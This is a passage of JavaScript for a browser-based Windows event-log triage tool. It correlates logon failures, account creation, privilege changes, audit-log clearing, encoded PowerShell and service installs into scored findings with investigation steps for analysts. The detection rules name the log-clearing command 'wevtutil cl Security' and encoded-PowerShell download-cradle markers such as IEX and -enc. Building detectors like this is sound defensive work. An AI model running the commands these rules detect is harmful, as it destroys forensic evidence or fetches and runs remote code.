    const serviceInstallEvents = [];

    // 1. Initial categorization pass
    events.forEach(ev => {
      const eid = ev.eventId;
      const acct = ev.accountName || ev.user;

      if (eid === '4624') {
        totalSuccessLogons++;
        if (!successByAccount[acct]) successByAccount[acct] = [];
        successByAccount[acct].push(ev);
      } else if (eid === '4625') {
        totalFailedLogons++;
        if (!failedByAccount[acct]) failedByAccount[acct] = [];
        failedByAccount[acct].push(ev);
      } else if (eid === '4720') {
        totalAccountsCreated++;
        createdAccounts.add(acct.toLowerCase());
        createdEvents.push(ev);
      } else if (eid === '4728' || eid === '4732') {
        totalPrivilegeChanges++;
        privilegeEvents.push(ev);
      } else if (eid === '1102') {
        totalAuditCleared++;
        auditClearEvents.push(ev);
      } else if (eid === '7045') {
        serviceInstallEvents.push(ev);
      }

      if (ev.telemetry && ev.telemetry.isObfuscatedPowerShell) {
        obfuscatedPowerShellEvents.push(ev);
      }
    });

    // ------------------------------------------------------------------------
    // RULE 4: SECURITY AUDIT LOG CLEARED (Event ID 1102)
    // ------------------------------------------------------------------------
    if (auditClearEvents.length > 0) {
      auditClearEvents.forEach((ev, idx) => {
        const who = ev.subjectUser || ev.user || 'Unknown Actor';
        const computer = ev.computer || 'Localhost';
        findings.push({
          id: `finding-audit-clear-${idx}`,
          name: 'Security Audit Log Cleared (Possible Defense Evasion)',
          severity: 'High',
          eventIds: ['1102'],
          account: who,
          timestamp: ev.timestamp,
          source: computer,
          observed: `Event ID 1102 recorded on ${computer}. The Windows Security audit log was cleared by account "${who}".`,
          whyItMatters: 'The Windows Security audit log was cleared. While this can occasionally occur during authorized maintenance or lab re-imaging, attackers frequently clear event logs using tools like wevtutil or PowerShell to destroy forensic evidence of their intrusion.',
          benignExplanation: 'Routine administrator maintenance, scheduled disk-cleanup scripting, or lab system preparation.',
          suggestedInvestigation: [
            `Verify whether account "${who}" had an approved change control request to clear event logs.`,
            `Check process creation logs (Event ID 4688) around ${ev.timestamp} for commands such as "wevtutil cl Security".`,
            `Review external centralized logging (SIEM/Syslog) or network tap captures for events recorded immediately prior to this clearing event.`,
            `Perform an immediate triage inspection on host "${computer}" for unauthorized persistence or lateral movement.`
          ]
        });

        scoreItems.push({
          name: 'Security Audit Log Cleared (1102)',
          points: 30,
          details: `Cleared by account ${who}`
        });
        totalScore += 30;
      });
    }

    // ------------------------------------------------------------------------
    // RULE 2: FAILED LOGONS FOLLOWED BY SUCCESS (Password Guessing Sequence)
    // ------------------------------------------------------------------------
    const correlatedGuessingUsers = new Set();

    Object.keys(failedByAccount).forEach(acct => {
      const fails = failedByAccount[acct];
      const successes = successByAccount[acct];

      // Check if user has multiple failures AND at least one success
      if (fails.length >= 3 && successes && successes.length > 0) {
        // Compare sequential row index or timestamps
        const firstFail = fails[0];
        const lastFail = fails[fails.length - 1];
        const success = successes[0]; // first success

        // If the success occurred after or adjacent to failures
        if (success.rowIndex > lastFail.rowIndex || success.rowIndex > firstFail.rowIndex) {
          correlatedGuessingUsers.add(acct);
          const srcIp = lastFail.sourceIp || success.sourceIp || 'Unknown IP';
          const host = lastFail.computer || success.computer;

          findings.push({
            id: `finding-guessing-success-${acct}`,
            name: 'Possible Password Guessing Followed by Successful Login',
            severity: 'High',
            eventIds: ['4625', '4624'],
            account: acct,
            timestamp: `${firstFail.timestamp} → ${success.timestamp}`,
            source: srcIp !== 'Unknown IP' ? `${srcIp} (${host})` : host,
            observed: `Account "${acct}" experienced ${fails.length} consecutive failed logon attempts (Event ID 4625), followed by a successful logon (Event ID 4624) from source ${srcIp}.`,
            whyItMatters: 'Repeated failed authentication attempts immediately followed by a successful login may indicate that an adversary eventually guessed or brute-forced the correct password. However, it can also represent a legitimate employee who simply forgot their password on the first few tries.',
            benignExplanation: 'A legitimate user mistyped their password several times (e.g. Caps Lock on) before correctly entering it.',
            suggestedInvestigation: [
              `Verify the source IP address (${srcIp}) and workstation to determine whether it corresponds to the user's expected physical location or VPN gateway.`,
              `Confirm with the employee "${acct}" whether they experienced login difficulties at ${firstFail.timestamp}.`,
              `Review all processes executed by "${acct}" (Event ID 4688) immediately following the successful login at ${success.timestamp}.`,
              `Check whether other accounts in the domain experienced failed login attempts from ${srcIp} during the same timeframe.`
            ]
          });

          scoreItems.push({
            name: 'Password Guessing Followed by Success',
            points: 25,
            details: `Account ${acct} (${fails.length} failures → success)`
          });
          totalScore += 25;
        }
      }
    });

    // ------------------------------------------------------------------------
    // RULE 1: REPEATED FAILED LOGONS (Threshold based)
    // ------------------------------------------------------------------------
    Object.keys(failedByAccount).forEach(acct => {
      const fails = failedByAccount[acct];
      const failCount = fails.length;

      // Only trigger standalone if not already alerted under Rule 2 (to prevent alert fatigue)
      if (failCount >= config.failedThreshold) {
        if (!correlatedGuessingUsers.has(acct)) {
          const firstFail = fails[0];
          const lastFail = fails[fails.length - 1];
          const srcIp = lastFail.sourceIp || firstFail.sourceIp || 'Unknown IP';

          findings.push({
            id: `finding-repeated-fails-${acct}`,
            name: 'Repeated Failed Logons (Authentication Spikes)',
            severity: failCount >= 10 ? 'High' : 'Medium',
            eventIds: ['4625'],
            account: acct,
            timestamp: `${firstFail.timestamp} → ${lastFail.timestamp}`,
            source: srcIp,
            observed: `Account "${acct}" incurred ${failCount} failed login attempts (Threshold: ${config.failedThreshold}). Failure reason: "${lastFail.failureReason || 'Bad password or unknown user'}".`,
            whyItMatters: 'Repeated failed logins may indicate brute-force password guessing, dictionary attacks, or password spraying. Alternatively, it frequently occurs when a service account password is changed but a background script or scheduled task continues using the old credentials.',
            benignExplanation: 'A user misconfigured a scheduled backup script, an application is using an expired cached service token, or a smartphone is repeatedly attempting to sync email with an outdated password.',
            suggestedInvestigation: [
              `Identify the source workstation or IP address (${srcIp}) generating the logon traffic.`,
              `Inspect failure sub-status code (e.g. 0xC000006A = bad password, 0xC0000064 = user name does not exist).`,
              `Check whether failures are localized to one account or spread across multiple domain accounts.`,
              `Determine whether account lockout policies were triggered.`
            ]
          });

          scoreItems.push({
            name: 'Repeated Failed Logons',
            points: 15,
            details: `Account ${acct} had ${failCount} failed attempts`
          });
          totalScore += 15;
        }
      }
    });

    // ------------------------------------------------------------------------
    // RULE 3: ACCOUNT CREATED THEN PRIVILEGE ADDED (4720 -> 4728/4732)
    // ------------------------------------------------------------------------
    const correlatedPrivilegeAccounts = new Set();

    privilegeEvents.forEach((privEv, idx) => {
      const targetMember = privEv.targetUser || privEv.telemetry.targetUser || '';
      const groupName = privEv.groupName || privEv.telemetry.groupName || 'Security Group';
      const actor = privEv.subjectUser || privEv.user || 'Administrator';
      const isPrivilegedGroup = config.adminKeywords.some(kw => groupName.toLowerCase().includes(kw));

      // Check if this member was newly created in this dataset
      const wasCreatedInDataset = createdAccounts.has(targetMember.toLowerCase());

      if (wasCreatedInDataset) {
        correlatedPrivilegeAccounts.add(targetMember.toLowerCase());

        findings.push({
          id: `finding-account-escalated-${targetMember}-${idx}`,
          name: 'New Account Created & Granted Elevated Privileges',
          severity: isPrivilegedGroup ? 'High' : 'Medium',
          eventIds: ['4720', privEv.eventId],
          account: targetMember,
          timestamp: privEv.timestamp,
          source: privEv.computer,
          observed: `Account "${targetMember}" was first created (Event ID 4720) and subsequently added to group "${groupName}" (Event ID ${privEv.eventId}) by "${actor}".`,
          whyItMatters: 'Creating an account and quickly adding it to a privileged local or domain group (e.g. Administrators) is a standard administrative task, but is also a classic technique used by attackers to establish administrative persistence and maintain backdoor access.',
          benignExplanation: 'A system administrator provisioning a new colleague or service account following an authorized IT service ticket.',
          suggestedInvestigation: [
            `Verify whether an authorized Helpdesk or IT Change Request exists for provisioning "${targetMember}".`,
            `Interview the creator account ("${actor}") to confirm the action was deliberate.`,
            `Check whether the new account has already logged on and what commands it executed.`,
            `Ensure the account follows the principle of least privilege (does it strictly require "${groupName}" rights?).`
          ]
        });

        scoreItems.push({
          name: 'New Account Elevated to Privileged Group',
          points: 25,
          details: `Account ${targetMember} added to ${groupName}`
        });
        totalScore += 25;
      } else if (isPrivilegedGroup) {
        // Not created in this dataset, but added to a sensitive group
        findings.push({
          id: `finding-priv-added-${idx}`,
          name: 'Member Added to Sensitive Security Group',
          severity: 'Medium',
          eventIds: [privEv.eventId],
          account: targetMember || 'Unknown Member',
          timestamp: privEv.timestamp,
          source: privEv.computer,
          observed: `User "${targetMember || 'Unknown'}" was added to privileged group "${groupName}" by "${actor}".`,
          whyItMatters: 'Modifications to administrative groups significantly impact the security boundary of the host or Active Directory domain.',
          benignExplanation: 'Planned administrative delegation or role transition.',
          suggestedInvestigation: [
            `Confirm authorization with IT management.`,
            `Audit recent actions performed by the approving user ("${actor}").`
          ]
        });

        scoreItems.push({
          name: 'Sensitive Group Modification',
          points: 15,
          details: `Group: ${groupName}`
        });
        totalScore += 15;
      }
    });

    // ------------------------------------------------------------------------
    // UNCORRELATED ACCOUNT CREATIONS (4720 without immediate group change)
    // ------------------------------------------------------------------------
    createdEvents.forEach((crEv, idx) => {
      const acct = crEv.accountName || crEv.targetUser;
      if (!correlatedPrivilegeAccounts.has(acct.toLowerCase())) {
        findings.push({
          id: `finding-acct-created-${idx}`,
          name: 'User Account Created (Standard Provisioning)',
          severity: 'Low',
          eventIds: ['4720'],
          account: acct,
          timestamp: crEv.timestamp,
          source: crEv.computer,
          observed: `New Windows user account "${acct}" was created by "${crEv.subjectUser || 'Administrator'}".`,
          whyItMatters: 'Account creation should always be accounted for in organizational directories.',
          benignExplanation: 'Standard onboarding of new employees or contractors.',
          suggestedInvestigation: [
            `Verify HR or IT ticket authorizing the creation of account "${acct}".`
          ]
        });

        scoreItems.push({
          name: 'New Account Created',
          points: 5,
          details: `Account ${acct}`
        });
        totalScore += 5;
      }
    });

    // ------------------------------------------------------------------------
    // OBFUSCATED POWERSHELL EXECUTION (4104 or encoded command lines)
    // ------------------------------------------------------------------------
    if (obfuscatedPowerShellEvents.length > 0) {
      obfuscatedPowerShellEvents.forEach((ev, idx) => {
        findings.push({
          id: `finding-obfuscated-ps-${idx}`,
          name: 'Obfuscated or Encoded PowerShell Script Block',
          severity: 'Medium',
          eventIds: [ev.eventId || '4104'],
          account: ev.user,
          timestamp: ev.timestamp,
          source: ev.computer,
          observed: `PowerShell execution detected containing encoded payload markers (e.g. FromBase64String, -enc, or IEX).`,
          whyItMatters: 'PowerShell script block logging (Event ID 4104) can provide valuable visibility into commands and scripts executed on the endpoint. Encoded or obfuscated strings are frequently used to conceal download cradles and bypass basic string detection.',
          benignExplanation: 'Legitimate software deployment frameworks (e.g. Microsoft Intune, SCCM, NinjaRMM) frequently use Base64-encoded command lines.',
          suggestedInvestigation: [
            'Base64-decode the scriptblock payload using CyberChef or PowerShell to read the plaintext code.',
            'Identify the parent process that invoked PowerShell.',
            'Review outbound network proxy or firewall logs for connections to unknown external IP addresses.'
          ]
        });

        scoreItems.push({
          name: 'Obfuscated PowerShell Execution',
          points: 15,
          details: `Host: ${ev.computer}`
        });
        totalScore += 15;
      });
    }

    // ------------------------------------------------------------------------
    // SERVICE INSTALLED (Event ID 7045)
    // ------------------------------------------------------------------------
    if (serviceInstallEvents.length > 0) {
      serviceInstallEvents.forEach((ev, idx) => {
        const svc = ev.serviceName || 'Unknown Service';
        findings.push({
          id: `finding-service-${idx}`,
          name: 'New Windows Service Installed',
          severity: 'Medium',
          eventIds: ['7045'],
          account: ev.user || 'SYSTEM',
          timestamp: ev.timestamp,
          source: ev.computer,
          observed: `Service "${svc}" was installed on ${ev.computer}.`,
          whyItMatters: 'Creation of a new Windows service can be legitimate software installation or potentially persistence-related activity.',
          benignExplanation: 'Software update, driver installation, or IT administration agent setup.',
          suggestedInvestigation: [
            `Verify service binary location and file digital signature.`,
            `Check whether the service binary resides in a suspicious user folder (e.g. C:\\Users\\Public or C:\\Windows\\Temp).`
          ]
        });

        scoreItems.push({
          name: 'New Service Installed (7045)',
          points: 10,
          details: `Service: ${svc}`
        });
        totalScore += 10;
      });
    }

    // Determine priority label for score
    let scoreLevel = 'Low';
    let scoreBadgeClass = 'level-low';
    if (totalScore >= 45) {
      scoreLevel = 'High Investigative Priority';
      scoreBadgeClass = 'level-high';
    } else if (totalScore >= 16) {
      scoreLevel = 'Medium Investigative Priority';
      scoreBadgeClass = 'level-med';
    } else {
      scoreLevel = 'Low Investigative Priority';
      scoreBadgeClass = 'level-low';
    }

    // Sort findings by severity priority
    const severityRank = { High: 3, Medium: 2, Low: 1, Informational: 0 };
    findings.sort((a, b) => (severityRank[b.severity] || 0) - (severityRank[a.severity] || 0));

    return {
      metrics: {
        totalEvents: events.length,
        totalSuccessLogons,
        totalFailedLogons,
        totalAccountsCreated,
        totalPrivilegeChanges,
        totalAuditCleared
      },
      score: {
        points: totalScore,
        level: scoreLevel,
        badgeClass: scoreBadgeClass,
        items: scoreItems
      },
      findings,
      adminEvents: [...createdEvents, ...privilegeEvents, ...serviceInstallEvents, ...auditClearEvents]
    };
  }

  // ==========================================================================
  // 6. UI RENDERING & DOM UPDATES
  // ==========================================================================

  const dom = {
    dropZone: document.getElementById('drop-zone'),
    fileInput: document.getElementById('file-input'),
    browseBtn: document.getElementById('browse-btn'),
    fileStatus: document.getElementById('file-status'),
    emptyState: document.getElementById('empty-state'),
    resultsDashboard: document.getElementById('results-dashboard'),
    
    // Sample buttons
    sampleNormalBtn: document.getElementById('sample-normal-btn'),
    sampleGuessingBtn: document.getElementById('sample-guessing-btn'),
    samplePersistenceBtn: document.getElementById('sample-persistence-btn'),
    sampleMixedBtn: document.getElementById('sample-mixed-btn'),
    
    // Settings
    failedThresholdInput: document.getElementById('failed-threshold-input'),
    failedThresholdVal: document.getElementById('failed-threshold-val'),
    adminGroupKeyword: document.getElementById('admin-group-keyword'),
    resetSettingsBtn: document.getElementById('reset-settings-btn'),
    
    // Metrics
    valTotalEvents: document.getElementById('val-total-events'),
    valSuccessLogons: document.getElementById('val-success-logons'),
    valFailedLogons: document.getElementById('val-failed-logons'),
    valAccountsCreated: document.getElementById('val-accounts-created'),
    valPrivilegeChanges: document.getElementById('val-privilege-changes'),
    valAuditCleared: document.getElementById('val-audit-cleared'),
    
    // Score
    investigativeScore: document.getElementById('investigative-score'),
    scoreBadge: document.getElementById('score-badge'),
    scoreBreakdownList: document.getElementById('score-breakdown-list'),
    
    // Findings
    findingsCountBadge: document.getElementById('findings-count-badge'),
    findingsContainer: document.getElementById('findings-container'),
    
    // Admin Timeline
    adminTimeline: document.getElementById('admin-timeline'),
    
    // Filters & Table
    filterSearch: document.getElementById('filter-search'),
    filterEventId: document.getElementById('filter-event-id'),
    filterAccount: document.getElementById('filter-account'),
    filterSeverity: document.getElementById('filter-severity'),
    clearFiltersBtn: document.getElementById('clear-filters-btn'),
    filterStatsText: document.getElementById('filter-stats-text'),
    eventsTbody: document.getElementById('events-tbody'),
    
    // Pagination
    paginationInfo: document.getElementById('pagination-info'),
    pagePrevBtn: document.getElementById('page-prev-btn'),
    pageNextBtn: document.getElementById('page-next-btn'),
    pageCurrent: document.getElementById('page-current'),
    
    // Modal
    modal: document.getElementById('event-detail-modal'),
    modalBackdrop: document.getElementById('modal-backdrop'),
    modalContent: document.getElementById('modal-content'),
    modalCloseBtn: document.getElementById('modal-close-btn'),
    modalCloseActionBtn: document.getElementById('modal-close-action-btn')
  };

  /**
   * Process raw CSV string, update state, and render UI
   */
  function processCsvText(csvText, sourceLabel) {
    try {
      showFileStatus(`Parsing ${sourceLabel}...`, 'normal');
      const rows = parseCsvTokens(csvText);
      const events = mapCsvRowsToEvents(rows);

      if (events.length === 0) {
        throw new Error('No valid events could be parsed from the file.');
      }

      parsedEvents = events;
      filteredEvents = [...parsedEvents];
      currentPage = 1;

      // Populate account filter dropdown
      populateAccountFilter(events);

      // Run triage correlation
      recomputeTriage();

      // Show results dashboard
      dom.emptyState.classList.add('hidden');
      dom.resultsDashboard.classList.remove('hidden');

      showFileStatus(`Successfully parsed ${events.length} events from ${sourceLabel}`, 'success');
    } catch (err) {
      console.error(err);
      showFileStatus(`Parse Error: ${err.message}`, 'error');
    }
  }

  function showFileStatus(message, type) {
    dom.fileStatus.className = `file-status ${type}`;
    dom.fileStatus.textContent = message;
    dom.fileStatus.classList.remove('hidden');
  }

  /**
   * Re-runs analysis with current configuration and updates UI views
   */
  function recomputeTriage() {
    if (!parsedEvents || parsedEvents.length === 0) return;

    const triage = runSecurityTriage(parsedEvents, currentConfig);
    triageFindings = triage.findings;

    // 1. Update Metrics Cards
    dom.valTotalEvents.textContent = triage.metrics.totalEvents.toLocaleString();
    dom.valSuccessLogons.textContent = triage.metrics.totalSuccessLogons.toLocaleString();
    dom.valFailedLogons.textContent = triage.metrics.totalFailedLogons.toLocaleString();
    dom.valAccountsCreated.textContent = triage.metrics.totalAccountsCreated.toLocaleString();
    dom.valPrivilegeChanges.textContent = triage.metrics.totalPrivilegeChanges.toLocaleString();
    dom.valAuditCleared.textContent = triage.metrics.totalAuditCleared.toLocaleString();

    // 2. Update Investigative Score
    dom.investigativeScore.textContent = triage.score.points;
    dom.scoreBadge.textContent = triage.score.level;
    dom.scoreBadge.className = `score-level-badge ${triage.score.badgeClass}`;

    // Score Breakdown
    dom.scoreBreakdownList.innerHTML = '';
    if (triage.score.items.length === 0) {
      const li = document.createElement('li');
      li.textContent = 'Standard baseline activity (+0 points)';
      dom.scoreBreakdownList.appendChild(li);
    } else {
      triage.score.items.forEach(item => {
        const li = document.createElement('li');
        li.innerHTML = `<span>${escapeHtml(item.name)} <small style="color:var(--text-dim);">(${escapeHtml(item.details)})</small></span> <span class="score-tag">+${item.points}</span>`;
        dom.scoreBreakdownList.appendChild(li);
      });
    }

    // 3. Render Correlated Findings Cards
    renderFindings(triage.findings);

    // 4. Render Admin Activity Timeline
    renderAdminTimeline(triage.adminEvents);

    // 5. Apply filters to raw events table
    applyFilters();
  }

  /**
   * Renders SOC finding cards with clean typography and step-by-step investigations
   */
  function renderFindings(findings) {
    dom.findingsContainer.innerHTML = '';
    dom.findingsCountBadge.textContent = `${findings.length} ${findings.length === 1 ? 'Finding' : 'Findings'}`;

    if (findings.length === 0) {
      const emptyDiv = document.createElement('div');
      emptyDiv.className = 'card';
      emptyDiv.style.textAlign = 'center';
      emptyDiv.style.padding = '2rem';
      emptyDiv.innerHTML = `
        <h4 style="color:var(--text-main); margin-bottom:0.5rem;">No Elevated Security Findings Detected</h4>
        <p style="color:var(--text-muted); font-size:0.85rem;">
          No events in this dataset met the threshold for correlated alerts. Routine operations observed.
        </p>
      `;
      dom.findingsContainer.appendChild(emptyDiv);
      return;
    }

    findings.forEach(f => {
      const card = document.createElement('article');
      const sevClass = `sev-${f.severity.toLowerCase()}`;
      card.className = `finding-card ${sevClass}`;

      const eventsBadge = f.eventIds.map(eid => `<span class="event-sequence-badge">ID ${escapeHtml(eid)}</span>`).join(' ');

      const stepsHtml = f.suggestedInvestigation.map(step => `<li>${escapeHtml(step)}</li>`).join('');

      card.innerHTML = `
        <div class="finding-header">
          <div class="finding-title-group">
            <span class="sev-badge ${sevClass}">${escapeHtml(f.severity)} Priority</span>
            <h3 class="finding-title">${escapeHtml(f.name)}</h3>
            <div>${eventsBadge}</div>
          </div>
          <div class="finding-meta-row">
            <span class="meta-item"><strong>Account:</strong> <span class="meta-code">${escapeHtml(f.account)}</span></span>
            <span class="meta-item"><strong>Source:</strong> <span class="meta-code">${escapeHtml(f.source || 'N/A')}</span></span>
            <span class="meta-item"><strong>Time:</strong> ${escapeHtml(f.timestamp)}</span>
          </div>
        </div>
        <div class="finding-body">
          <div class="finding-block finding-block-full">
            <h4>
              <svg width="15" height="15" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><circle cx="12" cy="12" r="10"/><line x1="12" y1="16" x2="12" y2="12"/><line x1="12" y1="8" x2="12.01" y2="8"/></svg>
              Observed Telemetry
            </h4>
            <div class="observed-box">${escapeHtml(f.observed)}</div>
          </div>

          <div class="finding-block">
            <h4>
              <svg width="15" height="15" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><polygon points="12 2 15.09 8.26 22 9.27 17 14.14 18.18 21.02 12 17.77 5.82 21.02 7 14.14 2 9.27 8.91 8.26 12 2"/></svg>
              Why This Matters
            </h4>
            <p>${escapeHtml(f.whyItMatters)}</p>
          </div>

          <div class="finding-block">
            <h4>
              <svg width="15" height="15" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><path d="M22 11.08V12a10 10 0 1 1-5.93-9.14"/><polyline points="22 4 12 14.01 9 11.01"/></svg>
              Possible Benign Explanation
            </h4>
            <p>${escapeHtml(f.benignExplanation)}</p>
          </div>

          <div class="finding-block finding-block-full">
            <h4>
              <svg width="15" height="15" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><polyline points="9 11 12 14 22 4"/><path d="M21 12v7a2 2 0 0 1-2 2H5a2 2 0 0 1-2-2V5a2 2 0 0 1 2-2h11"/></svg>
              Suggested SOC Analyst Next Steps
            </h4>
            <ol>${stepsHtml}</ol>
          </div>
        </div>
      `;

      dom.findingsContainer.appendChild(card);
    });
  }

  /**
   * Renders the Administrative & Privilege Activity section (Rule 5)
   */
  function renderAdminTimeline(adminEvents) {
    dom.adminTimeline.innerHTML = '';

    if (!adminEvents || adminEvents.length === 0) {
      const p = document.createElement('p');
      p.style.color = 'var(--text-muted)';
      p.style.fontSize = '0.85rem';
      p.textContent = 'No sensitive administrative or privilege events (4720, 4726, 4728, 4732, 7045, 1102) present in this log export.';
      dom.adminTimeline.appendChild(p);
      return;
    }

    adminEvents.forEach(ev => {
      const div = document.createElement('div');
      div.className = 'timeline-item';

      let tagColor = '#3b82f6';
      let tagBg = 'rgba(59, 130, 246, 0.15)';
      if (ev.eventId === '1102') {
        tagColor = '#ef4444';
        tagBg = 'rgba(239, 68, 68, 0.15)';
      } else if (ev.eventId === '4732' || ev.eventId === '4728') {
        tagColor = '#f59e0b';
        tagBg = 'rgba(245, 158, 11, 0.15)';
      }

      div.innerHTML = `
        <span class="timeline-time">${escapeHtml(ev.timestamp)}</span>
        <div class="timeline-content">
          <span class="timeline-event-tag" style="color:${tagColor}; background:${tagBg};">ID ${escapeHtml(ev.eventId)}</span>
          <strong>${escapeHtml(ev.catalog.title)}:</strong>
          <span>Account: <code>${escapeHtml(ev.targetUser || ev.user)}</code></span>
          ${ev.groupName ? ` | Group: <code>${escapeHtml(ev.groupName)}</code>` : ''}
          ${ev.serviceName ? ` | Service: <code>${escapeHtml(ev.serviceName)}</code>` : ''}
          ${ev.subjectUser ? ` | Performed by: <code>${escapeHtml(ev.subjectUser)}</code>` : ''}
        </div>
      `;
      dom.adminTimeline.appendChild(div);
    });
  }

  /**
   * Populates the Account dropdown filter from parsed events
   */
  function populateAccountFilter(events) {
    const accounts = new Set();
    events.forEach(ev => {
      if (ev.user && ev.user !== 'N/A') accounts.add(ev.user);
      if (ev.targetUser && ev.targetUser !== 'N/A') accounts.add(ev.targetUser);
    });

    const currentVal = dom.filterAccount.value;
    dom.filterAccount.innerHTML = '<option value="ALL">All Accounts</option>';

    Array.from(accounts).sort().forEach(acct => {
      const opt = document.createElement('option');
      opt.value = acct;
      opt.textContent = acct;
      dom.filterAccount.appendChild(opt);
    });

    if (accounts.has(currentVal)) {
      dom.filterAccount.value = currentVal;
    }
  }

  /**
   * Filters raw events table based on search input and dropdown selectors
   */
  function applyFilters() {
    if (!parsedEvents) return;

    const searchTerm = cleanStr(dom.filterSearch.value).toLowerCase();
    const eventIdFilter = dom.filterEventId.value;
    const accountFilter = dom.filterAccount.value;
    const severityFilter = dom.filterSeverity.value;

    filteredEvents = parsedEvents.filter(ev => {
      // Event ID filter
      if (eventIdFilter !== 'ALL' && ev.eventId !== eventIdFilter) {
        return false;
      }

      // Account filter
      if (accountFilter !== 'ALL') {
        const u = (ev.user || '').toLowerCase();
        const tu = (ev.targetUser || '').toLowerCase();
        const af = accountFilter.toLowerCase();
        if (u !== af && tu !== af) {
          return false;
        }
      }

      // Severity / Priority filter
      if (severityFilter !== 'ALL') {
        if (ev.catalog.defaultPriority !== severityFilter) {
          return false;
        }
      }

      // Search term filter
      if (searchTerm) {
        const combined = `${ev.eventId} ${ev.catalog.title} ${ev.user} ${ev.targetUser} ${ev.subjectUser} ${ev.computer} ${ev.sourceIp} ${ev.processName} ${ev.commandLine} ${ev.groupName} ${ev.rawMessage}`.toLowerCase();
        if (!combined.includes(searchTerm)) {
          return false;
        }
      }

      return true;
    });

    currentPage = 1;
    renderEventsTable();
  }

  /**
   * Renders paginated table rows with safe DOM escaping
   */
  function renderEventsTable() {
    dom.eventsTbody.innerHTML = '';

    const total = filteredEvents.length;
    const totalPages = Math.max(1, Math.ceil(total / pageSize));

    dom.filterStatsText.textContent = `Showing ${total} of ${parsedEvents.length} events`;

    if (total === 0) {
      const tr = document.createElement('tr');
      tr.innerHTML = `<td colspan="7" style="text-align:center; padding:1.5rem; color:var(--text-muted);">No events match the selected filters.</td>`;
      dom.eventsTbody.appendChild(tr);
      updatePaginationControls(0, 0, 1, 1);
      return;
    }

    const startIndex = (currentPage - 1) * pageSize;
    const endIndex = Math.min(startIndex + pageSize, total);
    const pageItems = filteredEvents.slice(startIndex, endIndex);

    pageItems.forEach(ev => {
      const tr = document.createElement('tr');

      const sev = ev.catalog.defaultPriority;
      const sevClass = `sev-${sev.toLowerCase()}`;

      // Build telemetry summary snippet
      let snippetHtml = `<div><strong>${escapeHtml(ev.catalog.title)}</strong></div>`;
      if (ev.logonType) {
        snippetHtml += `<div class="telemetry-row"><span class="telemetry-label">Logon Type:</span><span>${escapeHtml(ev.logonType)}</span></div>`;
      }
      if (ev.processName) {
        snippetHtml += `<div class="telemetry-row"><span class="telemetry-label">Process:</span><span>${escapeHtml(ev.processName)}</span></div>`;
      }
      if (ev.groupName) {
        snippetHtml += `<div class="telemetry-row"><span class="telemetry-label">Group:</span><span>${escapeHtml(ev.groupName)}</span></div>`;
      }
      if (ev.failureReason) {
        snippetHtml += `<div class="telemetry-row"><span class="telemetry-label">Failure:</span><span style="color:#fca5a5;">${escapeHtml(ev.failureReason)}</span></div>`;
      }

      tr.innerHTML = `
        <td class="td-time">${escapeHtml(ev.timestamp)}</td>
        <td class="td-event">${escapeHtml(ev.eventId)}</td>
        <td><span class="sev-badge ${sevClass}">${escapeHtml(sev)}</span></td>
        <td><code>${escapeHtml(ev.targetUser || ev.user)}</code></td>
        <td>${escapeHtml(ev.sourceIp || ev.computer || '-')}</td>
        <td class="td-telemetry">${snippetHtml}</td>
        <td>
          <button type="button" class="btn btn-ghost btn-sm inspect-btn" data-event-id="${escapeHtml(ev.id)}">Details</button>
        </td>
      `;

      dom.eventsTbody.appendChild(tr);
    });

    // Attach inspect click handlers
    dom.eventsTbody.querySelectorAll('.inspect-btn').forEach(btn => {
      btn.addEventListener('click', () => {
        const id = btn.getAttribute('data-event-id');
        const ev = parsedEvents.find(e => e.id === id);
        if (ev) openEventModal(ev);
      });
    });

    updatePaginationControls(startIndex + 1, endIndex, currentPage, totalPages);
  }

  function updatePaginationControls(start, end, page, totalPages) {
    dom.paginationInfo.textContent = `Showing ${start}-${end} of ${filteredEvents.length} events`;
    dom.pageCurrent.textContent = `Page ${page} of ${totalPages}`;
    dom.pagePrevBtn.disabled = page <= 1;
    dom.pageNextBtn.disabled = page >= totalPages;
  }

  /**
   * Opens raw event inspection modal with full details
   */
  function openEventModal(ev) {
    dom.modalContent.innerHTML = '';

    const wrap = document.createElement('div');
    wrap.innerHTML = `
      <div style="display:flex; justify-content:space-between; align-items:center; margin-bottom:1rem; flex-wrap:wrap; gap:0.5rem;">
        <span class="event-sequence-badge" style="font-size:0.85rem;">Event ID: ${escapeHtml(ev.eventId)}</span>
        <span class="sev-badge sev-${ev.catalog.defaultPriority.toLowerCase()}">${escapeHtml(ev.catalog.defaultPriority)} Priority</span>
        <span style="font-family:var(--font-mono); font-size:0.82rem; color:var(--text-dim);">${escapeHtml(ev.timestamp)}</span>
      </div>

      <h4 style="color:#ffffff; margin-bottom:0.25rem;">${escapeHtml(ev.catalog.title)}</h4>
      <p style="color:var(--text-muted); font-size:0.85rem; margin-bottom:1rem;">${escapeHtml(ev.catalog.analystContext)}</p>

      <div style="display:grid; grid-template-columns:1fr 1fr; gap:0.75rem; background:var(--bg-input); padding:0.85rem; border-radius:var(--radius-sm); border:1px solid var(--border-color); font-size:0.82rem;">
        <div><strong>Primary User:</strong> <code>${escapeHtml(ev.user)}</code></div>
        <div><strong>Target User:</strong> <code>${escapeHtml(ev.targetUser || '-')}</code></div>
        <div><strong>Subject User:</strong> <code>${escapeHtml(ev.subjectUser || '-')}</code></div>
        <div><strong>Computer / Host:</strong> ${escapeHtml(ev.computer)}</div>
        <div><strong>Source Network Address:</strong> ${escapeHtml(ev.sourceIp || 'N/A')}</div>
        <div><strong>Workstation:</strong> ${escapeHtml(ev.workstation || 'N/A')}</div>
        <div><strong>Logon Type:</strong> ${escapeHtml(ev.logonType || 'N/A')}</div>
        <div><strong>Audit Level:</strong> ${escapeHtml(ev.level)}</div>
      </div>

      <div style="margin-top:1.25rem;">
        <h5 style="color:var(--text-muted); font-size:0.8rem; text-transform:uppercase; letter-spacing:0.04em;">Full Event Message:</h5>
        <div class="raw-message-box">${escapeHtml(ev.rawMessage || 'No raw message text available.')}</div>
      </div>
    `;

    dom.modalContent.appendChild(wrap);
    dom.modal.classList.remove('hidden');
  }

  function closeModal() {
    dom.modal.classList.add('hidden');
  }

  // ==========================================================================
  // 7. EVENT LISTENERS & WIRING
  // ==========================================================================

  // File Input Change
  dom.fileInput.addEventListener('change', e => {
    const file = e.target.files[0];
    if (file) {
      const reader = new FileReader();
      reader.onload = evt => processCsvText(evt.target.result, file.name);
